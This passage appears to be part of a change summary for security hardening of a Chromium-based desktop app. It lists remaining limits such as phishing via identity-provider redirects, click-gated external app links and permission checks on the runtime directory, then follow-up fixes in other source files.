- The leniency's 6-page / 10-minute budget could cut off an unusually long federated chain;
  listing the hosts in `auth-domains` removes the limit for them. An attacker page reached
  through an IdP redirect can still render (phishing), for at most those 6 pages, but gets no
  bridge, notifications or permissions, and a popup's title names its host.
- Self-service IdP tenants (`<tenant>.okta.com`, Auth0, B2C) stay sign-in hosts in their
  tenant shape, since removing them would break Okta/Auth0 SSO for every user who hasn't
  listed their tenant. Deeper subdomains and marketing hosts no longer match.
- External app links need a click in the last 10 s. A page that launches `msteams:`/`zoommtg:`
  after a long asynchronous step following the click will be refused (logged). Links inside
  iframes work only when the frame is on the app's domains (or is an `about:blank`/`srcdoc`
  frame of the app's own origin, such as an HTML email body).
- `data:` top-level documents are blocked outright (Chromium already refuses most).
- Downloads stay silent (no dialog), as requested; the caps are generous for normal use.
- A runtime directory with group/other bits set is refused rather than repaired, so a user
  who chmod'ed it gets a logged error and no control socket until they `chmod 700` it.

**Not done here (other files).** `src/core/config.ts`: call `validateBindKey` in the `bind`
case (config warning) and clean `name` with `singleLine(name, 64)`. `src/main/window.ts`:
decide "our page" by `details.frame?.url`, not `sourceId`, and log `logSafe(details.message)`.
`src/main/theming.ts`: I2 above. `src/cli/control-client.ts`: check the runtime directory
(owner, mode, not a symlink) before connecting, so the CLI never talks to a socket in a
directory someone else created.
